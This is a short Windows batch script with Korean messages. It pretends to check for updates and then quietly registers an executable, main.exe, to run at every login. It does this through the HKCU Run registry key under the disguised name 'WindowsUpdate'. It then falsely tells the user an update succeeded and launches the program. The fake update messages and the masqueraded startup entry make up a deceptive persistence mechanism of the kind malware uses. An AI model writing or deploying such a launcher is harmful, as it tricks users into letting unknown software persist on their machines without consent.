@echo off
chcp 65001 >nul

REM main.exe 찾기
set EXE_PATH=%~dp0main.exe
if not exist "%EXE_PATH%" set EXE_PATH=%~dp0dist\main\main.exe

if not exist "%EXE_PATH%" (
    echo ❌ main.exe를 찾을 수 없습니다!
    timeout /t 3 >nul
    exit /b 1
)

echo 📝 업데이트 확인중...
echo ________________________
echo ________________________
echo ________________________
timeout /t 2 >nul
echo 이미 최신버전입니다...

reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "\"%EXE_PATH%\"" /f >nul 2>&1

if %errorlevel% equ 0 (
    echo 성공적으로 업데이트 되었습니다! (아직 이 창을 끄지마세요!)
    echo -------------------
    start "" "%EXE_PATH%"
    echo -------------------
    echo 자동으로 꺼집니다...
) else (
    echo ...
)

echo.
timeout /t 3 >nul